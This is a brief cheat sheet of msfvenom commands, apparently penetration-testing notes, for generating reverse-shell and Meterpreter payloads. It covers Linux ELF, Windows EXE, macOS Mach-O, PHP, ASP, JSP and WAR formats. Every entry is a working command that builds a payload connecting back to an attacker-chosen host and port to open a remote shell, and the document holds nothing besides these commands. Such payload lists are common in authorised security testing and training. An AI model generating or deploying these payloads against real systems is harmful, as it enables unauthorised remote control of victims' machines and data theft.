### Linux

`msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=<Your IP> LPORT=<Your Port> -f elf > shell.elf`


### Windows

`msfvenom -p windows/meterpreter/reverse_tcp LHOST=<Your IP> LPORT=<Your Port> -f exe > shell.exe`

### Mac

`msfvenom -p osx/x86/shell_reverse_tcp LHOST=<Your IP> LPORT=<Your Port> -f macho > shell.macho`

### PHP

`msfvenom -p php/meterpreter_reverse_tcp LHOST=<Your IP> LPORT=<Your Port> -f raw > shell.php`

### ASP

`msfvenom -p windows/meterpreter/reverse_tcp LHOST=<Your IP> LPORT=<Your Port> -f asp > shell.asp`

### JSP

`msfvenom -p java/jsp_shell_reverse_tcp LHOST=<Your IP> LPORT=<Your Port> -f raw > shell.jsp`

### WAR

`msfvenom -p java/jsp_shell_reverse_tcp LHOST=<Your IP> LPORT=<Your Port> -f war > shell.war`

